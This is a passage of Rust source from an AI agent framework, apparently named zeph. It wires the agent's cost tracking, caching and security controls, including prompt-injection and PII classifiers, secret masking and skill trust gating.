/// Wait for the next Ctrl+C: `sigint`, or a key press the CLI prompt reports on `prompt_presses`,
/// where the raw-mode terminal raises no SIGINT.
async fn next_ctrl_c(
    sigint: impl Future<Output = std::io::Result<()>>,
    prompt_presses: std::sync::Arc<tokio::sync::Notify>,
) -> std::io::Result<()> {
    tokio::select! {
        result = sigint => result,
        () = prompt_presses.notified() => Ok(()),
    }
}

/// Spawn [`handle_ctrl_c`] on [`next_ctrl_c`] under a supervisor of its own.
///
/// The session supervisor cannot own it: the shutdown this handler requests cancels that
/// supervisor's token, which would drop the handler before it can interrupt the shutdown.
pub(crate) fn spawn_ctrl_c_handler(
    cancel_signal: std::sync::Arc<tokio::sync::Notify>,
    shutdown_tx: tokio::sync::watch::Sender<bool>,
    prompt_presses: std::sync::Arc<tokio::sync::Notify>,
) -> zeph_common::TaskSupervisor {
    let supervisor = zeph_common::TaskSupervisor::new(tokio_util::sync::CancellationToken::new());
    let next_press = move || {
        next_ctrl_c(
            tokio::signal::ctrl_c(),
            std::sync::Arc::clone(&prompt_presses),
        )
    };
    let fut = handle_ctrl_c(next_press, cancel_signal, shutdown_tx);
    let cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(fut)));
    supervisor.spawn(zeph_common::TaskDescriptor {
        name: "ctrl_c_handler",
        restart: zeph_common::RestartPolicy::RunOnce,
        factory: move || {
            let f = cell.lock().take();
            async move {
                if let Some(f) = f {
                    f.await;
                }
            }
        },
    });
    supervisor
}

pub(crate) fn apply_response_cache<C: Channel>(
    agent: Agent<C>,
    enabled: bool,
    pool: zeph_db::DbPool,
    ttl_secs: u64,
    semantic_cache_enabled: bool,
    embed_model: String,
    cancel: tokio_util::sync::CancellationToken,
) -> (Agent<C>, Option<tokio::task::JoinHandle<()>>) {
    if !enabled {
        if semantic_cache_enabled {
            tracing::warn!("semantic_cache_enabled has no effect without response_cache_enabled");
        }
        return (agent, None);
    }
    let cache = std::sync::Arc::new(zeph_memory::ResponseCache::new(pool, ttl_secs));
    let cache_clone = std::sync::Arc::clone(&cache);
    let handle = tokio::spawn(async move {
        // EXEMPT(#5143): returns JoinHandle used by caller (runner.rs:3561 cache_cleanup_handle.abort())
        let mut interval = tokio::time::interval(std::time::Duration::from_hours(1));
        interval.tick().await; // skip immediate first tick
        loop {
            tokio::select! {
                () = cancel.cancelled() => {
                    tracing::debug!("response cache cleanup loop: shutting down");
                    break;
                }
                _ = interval.tick() => {
                    match cache_clone.cleanup(&embed_model).await {
                        Ok(n) if n > 0 => tracing::debug!("cleaned up {n} cache entries"),
                        Ok(_) => {}
                        Err(e) => tracing::warn!("response cache cleanup failed: {e:#}"),
                    }
                }
            }
        }
    });
    (agent.with_response_cache(cache), Some(handle))
}

fn build_cost_tracker(
    providers: &[zeph_config::ProviderEntry],
    budget: DailyBudget,
    ledger: DailyLedger,
) -> CostTracker {
    let mut tracker = CostTracker::with_ledger(budget, ledger);
    for entry in providers {
        if entry.provider_type == zeph_config::ProviderKind::Cocoon
            && let (Some(pricing), Some(model)) = (&entry.cocoon_pricing, &entry.model)
        {
            tracker = tracker.with_pricing(
                model,
                zeph_core::cost::ModelPricing {
                    prompt_cents_per_1k: pricing.prompt_cents_per_1k,
                    completion_cents_per_1k: pricing.completion_cents_per_1k,
                    // Cocoon sidecar does not charge separately for cached tokens
                    cache_read_cents_per_1k: CentsPer1k::new(0.0),
                    cache_write_cents_per_1k: CentsPer1k::new(0.0),
                },
            );
        }
    }
    tracker
}

/// Builds the budget-enforcing tracker for `[cost]`, or `None` when cost tracking is disabled.
///
/// Trackers built on clones of one `ledger` share the day's spend; the CLI, TUI and daemon pass
/// a fresh ledger, `zeph serve` passes one ledger for all of its sessions.
pub(crate) fn cost_tracker_from_config(
    cost: &zeph_config::CostConfig,
    providers: &[zeph_config::ProviderEntry],
    ledger: DailyLedger,
) -> Option<CostTracker> {
    cost.enabled.then(|| {
        build_cost_tracker(
            providers,
            DailyBudget::from_config(cost.max_daily_cents),
            ledger,
        )
    })
}

pub(crate) fn apply_cost_tracker<C: Channel>(
    agent: Agent<C>,
    config: &zeph_core::config::Config,
) -> Agent<C> {
    match cost_tracker_from_config(&config.cost, &config.llm.providers, DailyLedger::new()) {
        Some(tracker) => agent.with_cost_tracker(tracker),
        None => agent,
    }
}

/// Attaches a tracker that records cost for display only: `check_budget` always passes, so
/// `[cost] max_daily_cents` is not enforced (used for ACP sessions).
#[cfg(feature = "acp")]
pub(crate) fn apply_display_cost_tracker<C: Channel>(
    agent: Agent<C>,
    providers: Option<&[zeph_config::ProviderEntry]>,
) -> Agent<C> {
    match providers {
        Some(providers) => agent.with_cost_tracker(build_cost_tracker(
            providers,
            DailyBudget::Unlimited,
            DailyLedger::new(),
        )),
        None => agent,
    }
}

pub(crate) fn apply_summary_provider<C: Channel>(
    agent: Agent<C>,
    summary_provider: Option<zeph_llm::any::AnyProvider>,
) -> Agent<C> {
    if let Some(sp) = summary_provider {
        agent.with_summary_provider(sp)
    } else {
        agent
    }
}

/// Wires `[orchestration.adaptorch]` into an agent; every entry point builds its agent through
/// this so the setting behaves the same in all of them.
pub(crate) fn apply_topology_advisor<C: Channel>(
    agent: Agent<C>,
    advisor: Option<std::sync::Arc<zeph_orchestration::TopologyAdvisor>>,
) -> Agent<C> {
    if let Some(advisor) = advisor {
        agent.with_topology_advisor(advisor)
    } else {
        agent
    }
}

pub(crate) fn apply_quarantine_provider<C: Channel>(
    agent: Agent<C>,
    quarantine: Option<(zeph_llm::any::AnyProvider, zeph_sanitizer::QuarantineConfig)>,
) -> Agent<C> {
    if let Some((provider, config)) = quarantine {
        let provider = agent.metered(provider, zeph_memory::UsageSource::Background);
        let qs = zeph_sanitizer::quarantine::QuarantinedSummarizer::new(provider, &config);
        agent.with_quarantine_summarizer(qs)
    } else {
        agent
    }
}
pub(crate) fn apply_guardrail<C: Channel>(
    agent: Agent<C>,
    guardrail: Option<(
        zeph_llm::any::AnyProvider,
        zeph_sanitizer::guardrail::GuardrailConfig,
    )>,
) -> Agent<C> {
    if let Some((provider, config)) = guardrail {
        let provider = agent.metered(provider, zeph_memory::UsageSource::Background);
        match zeph_sanitizer::guardrail::GuardrailFilter::new(provider, &config) {
            Ok(filter) => agent.with_guardrail(filter),
            // Unreachable for a pair from `AppBuilder::build_guardrail_provider`, which has
            // already constructed the filter once.
            Err(e) => {
                tracing::error!(error = %e, "guardrail filter construction failed, guardrail disabled");
                agent
            }
        }
    } else {
        agent
    }
}

/// Build [`zeph_context::typed_page::TypedPagesState`] from config, or return `None` when disabled.
///
/// Opens the audit sink (async) before the synchronous agent builder chain so that
/// [`zeph_context::typed_page::CompactionAuditSink::open`] can be awaited here.
///
/// # Security
///
/// `config.memory.compression.typed_pages.audit_path` is **operator-only trusted input** — it is
/// read from the agent's configuration file, which already requires file-system write access.
/// No canonicalization or prefix-check is performed because the threat model does not include
/// less-privileged config editing. Do not propagate this path from end-user input.
#[tracing::instrument(name = "agent_setup.build_typed_pages_state", skip_all)]
pub(crate) async fn build_typed_pages_state(
    config: &Config,
    supervisor: Option<&zeph_common::TaskSupervisor>,
) -> Option<Arc<zeph_context::typed_page::TypedPagesState>> {
    use zeph_config::TypedPagesEnforcement;
    use zeph_context::typed_page::{CompactionAuditSink, InvariantRegistry, TypedPagesState};

    let tp_cfg = &config.memory.compression.typed_pages;
    if !tp_cfg.enabled {
        return None;
    }

    let audit_sink = if tp_cfg.audit_path.is_empty() {
        // Derive a default audit path from the SQLite parent directory.
        let default_path = Path::new(&config.memory.sqlite_path)
            .parent()
            .map(|p| p.join("audit").join("compaction.jsonl"));

        if let Some(path) = default_path {
            match CompactionAuditSink::open(&path, tp_cfg.audit_channel_capacity, supervisor).await
            {
                Ok(sink) => {
                    tracing::info!(
                        path = %path.display(),
                        "typed-pages audit sink opened (default path)"
                    );
                    Some(sink)
                }
                Err(e) => {
                    tracing::warn!(
                        "typed-pages audit sink could not be opened at default path, audit disabled: {e:#}"
                    );
                    None
                }
            }
        } else {
            None
        }
    } else {
        let path = PathBuf::from(&tp_cfg.audit_path);
        match CompactionAuditSink::open(&path, tp_cfg.audit_channel_capacity, supervisor).await {
            Ok(sink) => {
                tracing::info!(path = %path.display(), "typed-pages audit sink opened");
                Some(sink)
            }
            Err(e) => {
                tracing::warn!("typed-pages audit sink could not be opened, audit disabled: {e:#}");
                None
            }
        }
    };

    let is_active = tp_cfg.enforcement == TypedPagesEnforcement::Active;
    Some(Arc::new(TypedPagesState {
        registry: InvariantRegistry::default(),
        audit_sink,
        is_active,
    }))
}

/// Decomposed inputs for [`apply_security_pipeline`] — the single call site all four entry
/// points (`runner.rs`, `daemon.rs`, `acp.rs`, `serve/agent_factory.rs`) use to wire every
/// security-relevant `AgentBuilder` setter in one place, in the correct order, so a future entry
/// point cannot silently omit one (tracked defect class: `#6581`).
///
/// Takes decomposed values rather than `&Config` because `acp.rs`'s `SharedAgentDeps` and
/// `serve/deps.rs`'s `ServeAgentDeps` never hold a full `Config` — they decompose config into
/// per-session fields at connection/session-build time (matching [`apply_vigil`]'s and
/// `apply_injection_classifier_with_cfg`'s existing convention).
pub(crate) struct SecurityWiringInputs {
    /// The `Arc` returned by [`wire_risk_chain`] — the same instance attached to the entry
    /// point's `ShellExecutor` (#6578).
    pub(crate) risk_chain_accumulator: Arc<zeph_tools::RiskChainAccumulator>,
    /// `config.memory.shadow_memory.clone()` (#6579).
    pub(crate) mage_accumulator_config: zeph_config::TrajectoryRiskAccumulatorConfig,
    /// The result of [`build_typed_pages_state`] (#6574).
    pub(crate) typed_pages_state: Option<Arc<zeph_context::typed_page::TypedPagesState>>,
    /// Shared risk slot (spec 050 Invariant 2) — same `Arc` passed to
    /// `PolicyGateExecutor`/`ScopedToolExecutor`.
    pub(crate) trajectory_risk_slot: zeph_tools::TrajectoryRiskSlot,
    /// Shared signal queue (spec 050 §2) — same `Arc` passed to
    /// `PolicyGateExecutor`/`ScopedToolExecutor`.
    pub(crate) trajectory_signal_queue: zeph_tools::RiskSignalQueue,
    /// `config.security.trajectory.clone()`.
    pub(crate) trajectory_config: zeph_config::TrajectorySentinelConfig,
    /// Write-time memory-consent trust slot (#6490), shared with the memory tool executor.
    pub(crate) memory_consent_trust_slot: zeph_core::memory_tools::MemoryConsentTrustSlot,
    /// `Some` when `security.shadow_sentinel.enabled = true` for this session (spec 050 Phase 2).
    pub(crate) shadow_sentinel: Option<Arc<zeph_core::agent::shadow_sentinel::ShadowSentinel>>,
    /// `config.security.vigil.clone()`.
    pub(crate) vigil_config: zeph_config::VigilConfig,
    /// `Some(config.hooks.clone())` to wire hooks; `None` to skip (bare/safe-mode gate) —
    /// mirrors the existing `if !bare/safe_mode { with_hooks_config }` pattern.
    pub(crate) hooks_config: Option<zeph_config::HooksConfig>,
    /// Single writer of the agent's MCP tool list (#7075); also publishes the registry handle the
    /// gates and the sentinel read.
    pub(crate) mcp_tool_list: zeph_mcp::McpToolListWriter,
    /// `config.classifiers.clone()` — drives both the injection classifier (#6580) and the
    /// enforcement mode (D3, #6581); the pipeline applies enforcement mode AFTER the injection
    /// classifier (verified ordering constraint).
    #[cfg(feature = "classifiers")]
    pub(crate) classifiers_config: zeph_config::ClassifiersConfig,
    /// `config.skills.learning` feedback/reward-signal classifier (`detector_mode = "model"`).
    pub(crate) llm_classifier: Option<zeph_llm::classifier::llm::LlmClassifier>,
}

/// Wires every security-relevant `AgentBuilder` setter onto `agent` in one call — the shell
/// risk-chain accumulator (#6578), the MAGE trajectory-risk gate (#6579), typed-page CAM
/// fidelity enforcement (#6574), the trajectory sentinel risk slot/signal queue/config, the
/// write-time memory-consent trust slot (#6490), `ShadowSentinel` (spec 050 Phase 2), VIGIL
/// (#6581), hooks (D1), the MCP tool list writer (D2), and — when the `classifiers`
/// feature is enabled — the ML injection classifier followed by its enforcement mode (D3).
///
/// Supersedes the narrower `apply_entrypoint_security_controls` (#6574/#6578/#6579): that helper
/// only covered 3 of these setters, leaving the rest to drift independently across
/// `runner.rs`/`daemon.rs`/`acp.rs`/`serve/agent_factory.rs` — `with_hooks_config` was missing
/// entirely from `serve`, `with_enforcement_mode` was inlined (bypassing the ordering
/// constraint) in `acp.rs`/`serve/agent_factory.rs`, and the MCP tool-id handle built in
/// `serve/agent_factory.rs` was never attached to the `Agent` at all.
///
/// # Ordering
///
/// The injection classifier is applied before `with_enforcement_mode` — `with_enforcement_mode`
/// is a no-op unless a classifier is already attached to the sanitizer. This function encodes
/// that ordering internally so no call site can get it wrong.
pub(crate) fn apply_security_pipeline<C: Channel>(
    agent: Agent<C>,
    inputs: SecurityWiringInputs,
) -> Agent<C> {
    let agent = agent
        .with_risk_chain_accumulator(inputs.risk_chain_accumulator)
        .with_mage_accumulator_config(inputs.mage_accumulator_config)
        .with_typed_pages_state(inputs.typed_pages_state);

    let agent = agent
        .with_trajectory_risk_slot(inputs.trajectory_risk_slot)
        .with_signal_queue(inputs.trajectory_signal_queue)
        .with_trajectory_config(inputs.trajectory_config)
        .0;

    let agent = agent.with_memory_consent_trust_slot(inputs.memory_consent_trust_slot);

    let agent = if let Some(sentinel) = inputs.shadow_sentinel {
        agent.with_shadow_sentinel(sentinel)
    } else {
        agent
    };

    let agent = apply_vigil(agent, &inputs.vigil_config);

    let agent = if let Some(ref hooks) = inputs.hooks_config {
        agent.with_hooks_config(hooks)
    } else {
        agent
    };

    let agent = agent.with_mcp_tool_list(inputs.mcp_tool_list);

    #[cfg(feature = "classifiers")]
    let agent = {
        let agent = apply_injection_classifier_with_cfg(agent, &inputs.classifiers_config);
        apply_enforcement_mode_with_cfg(agent, &inputs.classifiers_config)
    };

    if let Some(fc) = inputs.llm_classifier {
        agent.with_llm_classifier(fc)
    } else {
        agent
    }
}

/// Wire the `CandleClassifier` injection backend into the agent's sanitizer (takes `ClassifiersConfig` directly).
#[cfg(feature = "classifiers")]
pub(crate) fn apply_injection_classifier_with_cfg<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    classifiers: &zeph_core::config::ClassifiersConfig,
) -> zeph_core::agent::Agent<C> {
    if !classifiers.enabled {
        return agent;
    }
    let mut classifier =
        zeph_llm::classifier::candle::CandleClassifier::new(classifiers.injection_model.as_str());
    if let Some(hash) = &classifiers.injection_model_sha256 {
        classifier = classifier.with_sha256(hash.as_str());
    }
    if let Some(token) = &classifiers.hf_token {
        classifier = classifier.with_hf_token(token.as_str());
    }
    let backend = std::sync::Arc::new(classifier);
    tracing::info!(
        repo_id = %classifiers.injection_model,
        scan_user_input = classifiers.scan_user_input,
        "ML injection classifier attached (model loads lazily on first use)"
    );
    agent
        .with_injection_classifier(
            backend,
            classifiers.timeout_ms,
            classifiers.injection_threshold.get(),
            classifiers.injection_threshold_soft.get(),
        )
        .with_scan_user_input(classifiers.scan_user_input)
}

/// Wire the `CandlePiiClassifier` NER backend into the agent's sanitizer.
///
/// Only active when `classifiers.enabled = true` and `classifiers.pii_enabled = true`.
#[cfg(feature = "classifiers")]
pub(crate) fn apply_pii_classifier<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    config: &Config,
) -> zeph_core::agent::Agent<C> {
    apply_pii_classifier_with_cfg(agent, &config.classifiers)
}

/// Wire the `CandlePiiClassifier` NER backend into the agent's sanitizer (takes `ClassifiersConfig` directly).
#[cfg(feature = "classifiers")]
pub(crate) fn apply_pii_classifier_with_cfg<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    classifiers: &zeph_core::config::ClassifiersConfig,
) -> zeph_core::agent::Agent<C> {
    if !classifiers.enabled || !classifiers.pii_enabled {
        return agent;
    }
    let mut pii_backend = zeph_llm::classifier::candle_pii::CandlePiiClassifier::new(
        classifiers.pii_model.as_str(),
        classifiers.pii_threshold,
    );
    if let Some(hash) = &classifiers.pii_model_sha256 {
        pii_backend = pii_backend.with_sha256(hash.as_str());
    }
    if let Some(token) = &classifiers.hf_token {
        pii_backend = pii_backend.with_hf_token(token.as_str());
    }
    let backend_arc: std::sync::Arc<dyn zeph_llm::classifier::PiiDetector> =
        std::sync::Arc::new(pii_backend);
    tracing::info!(
        repo_id = %classifiers.pii_model,
        threshold = classifiers.pii_threshold,
        allowlist_len = classifiers.pii_ner_allowlist.len(),
        "PII classifier attached (model loads lazily on first use)"
    );
    let agent = agent.with_pii_detector(backend_arc, classifiers.pii_threshold);
    if classifiers.pii_ner_allowlist.is_empty() {
        agent
    } else {
        agent.with_pii_ner_allowlist(classifiers.pii_ner_allowlist.clone())
    }
}

/// Wire the `CandleNerClassifier` into the PII union merge pipeline.
///
/// Only active when `classifiers.enabled = true` AND `security.pii_filter.enabled = true`.
/// Uses `classifiers.ner_model` as the NER model repo ID.
#[cfg(feature = "classifiers")]
pub(crate) fn apply_pii_ner_classifier<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    config: &Config,
) -> zeph_core::agent::Agent<C> {
    apply_pii_ner_classifier_with_cfg(
        agent,
        &config.classifiers,
        config.security.pii_filter.enabled,
    )
}

/// Wire the `CandleNerClassifier` into the PII union merge pipeline (takes `ClassifiersConfig`
/// and the `security.pii_filter.enabled` flag directly).
///
/// Only active when `classifiers.enabled = true` AND `pii_filter_enabled = true`.
/// Uses `classifiers.ner_model` as the NER model repo ID.
#[cfg(feature = "classifiers")]
pub(crate) fn apply_pii_ner_classifier_with_cfg<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    classifiers: &zeph_core::config::ClassifiersConfig,
    pii_filter_enabled: bool,
) -> zeph_core::agent::Agent<C> {
    if !classifiers.enabled || !pii_filter_enabled {
        return agent;
    }
    let mut ner_classifier = zeph_llm::classifier::ner::CandleNerClassifier::new(
        classifiers.pii_model.as_str(),
        classifiers.pii_threshold,
    );
    if let Some(token) = &classifiers.hf_token {
        ner_classifier = ner_classifier.with_hf_token(token.as_str());
    }
    let backend = std::sync::Arc::new(ner_classifier);
    tracing::info!(
        repo_id = %classifiers.pii_model,
        threshold = classifiers.pii_threshold,
        "NER PII classifier attached for union merge pipeline (model loads lazily on first use)"
    );
    agent.with_pii_ner_classifier(
        backend,
        classifiers.timeout_ms,
        classifiers.pii_ner_max_chars,
        classifiers.pii_ner_circuit_breaker,
    )
}

/// Wire `enforcement_mode` from config into the agent's injection classifier (takes
/// `ClassifiersConfig` directly).
///
/// Must be called AFTER `apply_injection_classifier_with_cfg` so the sanitizer already has a
/// classifier attached — [`apply_security_pipeline`] encodes this ordering. Safe to call when
/// classifiers are disabled (no-op).
#[cfg(feature = "classifiers")]
pub(crate) fn apply_enforcement_mode_with_cfg<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    classifiers: &zeph_core::config::ClassifiersConfig,
) -> zeph_core::agent::Agent<C> {
    if !classifiers.enabled {
        return agent;
    }
    agent.with_enforcement_mode(classifiers.enforcement_mode)
}

/// Wire the three-class `AlignSentinel` refinement model into the agent's sanitizer.
///
/// Only active when `classifiers.enabled = true` and `classifiers.three_class_model` is set.
#[cfg(feature = "classifiers")]
pub(crate) fn apply_three_class_classifier<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    config: &Config,
) -> zeph_core::agent::Agent<C> {
    apply_three_class_classifier_with_cfg(agent, &config.classifiers)
}

/// Wire the three-class `AlignSentinel` refinement model into the agent's sanitizer (takes `ClassifiersConfig` directly).
#[cfg(feature = "classifiers")]
pub(crate) fn apply_three_class_classifier_with_cfg<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    classifiers: &zeph_core::config::ClassifiersConfig,
) -> zeph_core::agent::Agent<C> {
    let Some(ref repo_id) = classifiers.three_class_model else {
        return agent;
    };
    if !classifiers.enabled {
        return agent;
    }
    let mut classifier =
        zeph_llm::classifier::three_class::CandleThreeClassClassifier::new(repo_id.as_str());
    if let Some(token) = &classifiers.hf_token {
        classifier = classifier.with_hf_token(token.as_str());
    }
    if let Some(hash) = &classifiers.three_class_model_sha256 {
        classifier = classifier.with_sha256(hash.as_str());
    }
    let backend = std::sync::Arc::new(classifier);
    tracing::info!(
        repo_id = %repo_id,
        threshold = classifiers.three_class_threshold.get(),
        "three-class AlignSentinel classifier attached (model loads lazily on first use)"
    );
    agent.with_three_class_classifier(backend, classifiers.three_class_threshold.get())
}

/// Wire the `TurnCausalAnalyzer` into the agent's security config.
///
/// Only active when `security.causal_ipi.enabled = true`.
/// Wire the VIGIL pre-sanitizer gate into the agent from the full config.
///
/// This must NOT be called for subagent sessions — subagent builders omit this call,
/// leaving `SecurityState::vigil = None` (the subagent exemption invariant, spec FR-009).
pub(crate) fn apply_vigil<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    vigil: &zeph_config::VigilConfig,
) -> zeph_core::agent::Agent<C> {
    if !vigil.enabled {
        return agent;
    }
    tracing::info!(
        strict_mode = vigil.strict_mode,
        extra_patterns = vigil.extra_patterns.len(),
        "VIGIL pre-sanitizer gate enabled"
    );
    agent.with_vigil_config(vigil.clone())
}

/// Wire the `TurnCausalAnalyzer` into the agent's security config.
///
/// `resolved_provider` comes from `AppBuilder::build_causal_ipi_provider` and serves the probe
/// calls. When `None`, `provider` (the session's primary) is used as fallback.
///
/// `secret_registry`, when `Some`, wraps the probe provider so its outbound `.chat()` calls
/// mask registered secrets (#5437) — this analyzer is constructed and stored independently of
/// the Agent's own provider fields, so it is not covered by `Agent::with_secret_registry`'s
/// retroactive wrap and must be masked explicitly here.
pub(crate) fn apply_causal_analyzer_with_cfg<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    provider: zeph_llm::any::AnyProvider,
    resolved_provider: Option<zeph_llm::any::AnyProvider>,
    causal_config: &zeph_sanitizer::causal_ipi::CausalIpiConfig,
    secret_registry: Option<&Arc<zeph_sanitizer::secret_mask::SecretMaskRegistry>>,
) -> zeph_core::agent::Agent<C> {
    let agent = agent.with_shadow_memory_config(&causal_config.shadow_memory);
    if !causal_config.enabled {
        return agent;
    }
    let probe_provider = agent.metered(
        resolved_provider.unwrap_or(provider),
        zeph_memory::UsageSource::Background,
    );
    let probe_provider = match secret_registry {
        Some(registry) => probe_provider
            .masked(Arc::clone(registry) as Arc<dyn zeph_llm::masking::OutboundMasker>),
        None => probe_provider,
    };
    let analyzer =
        zeph_sanitizer::causal_ipi::TurnCausalAnalyzer::new(probe_provider, causal_config);
    tracing::info!(
        threshold = causal_config.threshold.get(),
        probe_timeout_ms = causal_config.probe_timeout_ms,
        "causal IPI analyzer attached"
    );
    agent.with_causal_analyzer(analyzer)
}

/// Wire the SONAR `NliSanitizer` into the agent's security config.
///
/// `resolved_provider` comes from `AppBuilder::build_nli_provider` and serves the entailment
/// calls. When `None`, `provider` (the session's primary) is used as fallback.
/// No-op when `nli_config.enabled` is `false`.
///
/// `secret_registry`, when `Some`, wraps the NLI provider so its outbound entailment calls
/// mask registered secrets (#5437) — like the causal analyzer, this sanitizer holds its own
/// provider handle outside the Agent's provider fields and needs an explicit wrap here.
pub(crate) fn apply_nli_sanitizer_with_cfg<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    provider: zeph_llm::any::AnyProvider,
    resolved_provider: Option<zeph_llm::any::AnyProvider>,
    nli_config: &zeph_sanitizer::nli::NliConfig,
    secret_registry: Option<&Arc<zeph_sanitizer::secret_mask::SecretMaskRegistry>>,
) -> zeph_core::agent::Agent<C> {
    if !nli_config.enabled {
        return agent;
    }
    let nli_provider = agent.metered(
        resolved_provider.unwrap_or(provider),
        zeph_memory::UsageSource::Background,
    );
    let nli_provider = match secret_registry {
        Some(registry) => {
            nli_provider.masked(Arc::clone(registry) as Arc<dyn zeph_llm::masking::OutboundMasker>)
        }
        None => nli_provider,
    };
    let dyn_provider: Arc<dyn zeph_llm::LlmProviderDyn> = Arc::new(nli_provider);
    let sanitizer = zeph_sanitizer::nli::NliSanitizer::new(nli_config.clone(), Some(dyn_provider));
    tracing::info!(
        threshold = nli_config.threshold,
        timeout_ms = nli_config.timeout_ms,
        "NLI sanitizer attached"
    );
    agent.with_nli_sanitizer(sanitizer)
}

/// Wire the PAAC `SecretMaskRegistry` into the agent's security config.
///
/// The registry is created once at bootstrap (gated on
/// `security.content_isolation.secret_masking.enabled`) and shared across the outbound LLM
/// masking boundary (`llm_dispatch.rs`) and the tool-dispatch unmasking boundary
/// (`tier_loop.rs`). No-op when `registry` is `None` (masking disabled).
pub(crate) fn apply_secret_masking<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    registry: Option<Arc<zeph_sanitizer::secret_mask::SecretMaskRegistry>>,
) -> zeph_core::agent::Agent<C> {
    if let Some(registry) = registry {
        tracing::info!("secret mask registry attached");
        agent.with_secret_registry(registry)
    } else {
        agent
    }
}

/// Builds a `SelfCheckPipeline` from `config.quality.self_check` (#5951), shared by every agent
/// entry point (CLI's `runner.rs`, `acp.rs`'s `spawn_acp_agent`, `daemon.rs`'s `run_daemon`,
/// `serve/agent_factory.rs`) so the Proposer -> Checker MARCH quality-verification pass runs
/// uniformly regardless of transport instead of being CLI-only.
///
/// `SelfCheckPipeline` clones `provider` for its own Proposer/Checker roles rather than reading
/// it off the (already-masked) `Agent`, so it is not covered by `Agent::with_secret_registry`'s
/// retroactive wrap (#5437 round-3) and needs this explicit mask here.
///
/// Returns `None` when `self_check` is disabled or pipeline construction fails (logged as a
/// warning — a construction failure degrades to "no self-check" rather than aborting startup).
pub(crate) fn build_quality_pipeline(
    config: &Config,
    provider: &zeph_llm::any::AnyProvider,
    secret_registry: Option<&Arc<zeph_sanitizer::secret_mask::SecretMaskRegistry>>,
) -> Option<Arc<zeph_core::quality::SelfCheckPipeline>> {
    if !config.quality.self_check {
        return None;
    }
    let quality_provider = match secret_registry {
        Some(registry) => provider
            .clone()
            .masked(Arc::clone(registry) as Arc<dyn zeph_llm::masking::OutboundMasker>),
        None => provider.clone(),
    };
    match zeph_core::quality::SelfCheckPipeline::build(
        &zeph_core::quality::QualityConfig::from(&config.quality),
        &quality_provider,
    ) {
        Ok(pipeline) => Some(pipeline),
        Err(e) => {
            tracing::warn!(error = %e, "self-check pipeline init failed");
            None
        }
    }
}

/// Builds `load_skill`'s [`SkillLoaderExecutor`](zeph_core::SkillLoaderExecutor) and
/// `invoke_skill`'s [`SkillInvokeExecutor`](zeph_core::SkillInvokeExecutor) sharing one
/// `trust_snapshot` `Arc`, shared by every agent entry point (CLI's `runner.rs`, `acp.rs`'s
/// `spawn_acp_agent`, `daemon.rs`'s `run_daemon`) so the two skill-body tools cannot construct
/// independent trust state and drift apart (#6049).
///
/// Closes #6050 by construction: prior to this helper, `SkillLoaderExecutor` could be (and was)
/// built without a `trust_snapshot` at all, bypassing the trust gate entirely for `load_skill`.
/// The returned `Arc` is the single per-turn snapshot written once by
/// `apply_skill_trust_and_gating` and read lock-free by both executors — callers must also
/// thread it into `.with_trust_snapshot(...)` on the agent builder (the `SkillState` writer) so
/// all three holders share the same instance.
///
/// Also creates the shared per-turn [`zeph_common::TurnTrustFloor`] (#6701) and wires it into
/// both executors via `with_turn_trust_floor`, so an explicit `invoke_skill`/`load_skill` of a
/// Quarantined body folds the turn's trust down (RC-3). The floor is created here (rather than
/// inside `apply_common_tool_gating`) because this function's outputs feed into the composite
/// tree `apply_common_tool_gating` gates — callers MUST pass the returned floor into that call
/// so `TrustGateExecutor` shares the identical cell.
#[expect(
    clippy::type_complexity,
    reason = "alias keeps the existing concrete type visible at the boundary where it is consumed"
)] // 4-tuple of pre-existing types (executors + shared snapshot + trust floor); a type alias would only rename these once, at one call site
pub(crate) fn build_skill_executors(
    registry: &Arc<RwLock<zeph_skills::registry::SkillRegistry>>,
) -> (
    zeph_core::SkillLoaderExecutor,
    zeph_core::SkillInvokeExecutor,
    Arc<RwLock<std::collections::HashMap<String, zeph_core::SkillTrustSnapshot>>>,
    zeph_common::TurnTrustFloor,
) {
    let trust_snapshot: Arc<
        RwLock<std::collections::HashMap<String, zeph_core::SkillTrustSnapshot>>,
    > = Arc::new(RwLock::new(std::collections::HashMap::new()));
    let turn_trust_floor = zeph_common::TurnTrustFloor::default();
    let loader =
        zeph_core::SkillLoaderExecutor::new(Arc::clone(registry), Arc::clone(&trust_snapshot))
            .with_turn_trust_floor(turn_trust_floor.clone());
    let invoker =
        zeph_core::SkillInvokeExecutor::new(Arc::clone(registry), Arc::clone(&trust_snapshot))
            .with_turn_trust_floor(turn_trust_floor.clone());
    (loader, invoker, trust_snapshot, turn_trust_floor)
}

/// Wires a [`zeph_core::debug_dump::DebugDumper`] into `agent` for `dir`/`format`, shared by
/// every agent entry point that honors `[debug] enabled = true` (CLI, ACP, daemon, serve-sessions).
///
/// Logs and falls back to `agent` unchanged on initialization failure rather than propagating
/// the error, matching the original per-site behavior. Returns the effective dump directory
/// alongside the agent — the dumper's own per-run subdirectory on success, or `dir` unchanged on
/// failure — so callers needing the directory for further wiring (e.g. `src/runner.rs`'s
/// trace-collector setup) don't have to duplicate the `DebugDumper::new` match arm.
pub(crate) fn apply_debug_dumper<C: Channel>(
    agent: Agent<C>,
    dir: &Path,
    format: zeph_core::debug_dump::DumpFormat,
    include_raw_images: bool,
) -> (Agent<C>, PathBuf) {
    match zeph_core::debug_dump::DebugDumper::new(dir, format) {
        Ok(dumper) => {
            let dumper = dumper.with_include_raw_images(include_raw_images);
            let session_dir = dumper.dir().to_owned();
            (agent.with_debug_dumper(dumper), session_dir)
        }
        Err(e) => {
            tracing::warn!(error = %e, "debug dump initialization failed");
            (agent, dir.to_owned())
        }
    }
}

/// Resolve the workspace root to index: `config.workspace_root` when set (canonicalized,
/// falling back to the raw path if canonicalization fails), otherwise the process's current
/// working directory. Shared by the background indexer and the `IndexMcpServer` retrieval path
/// so both honor `index.workspace_root` identically.
fn resolve_workspace_root(config: &IndexConfig) -> PathBuf {
    config.workspace_root.as_deref().map_or_else(
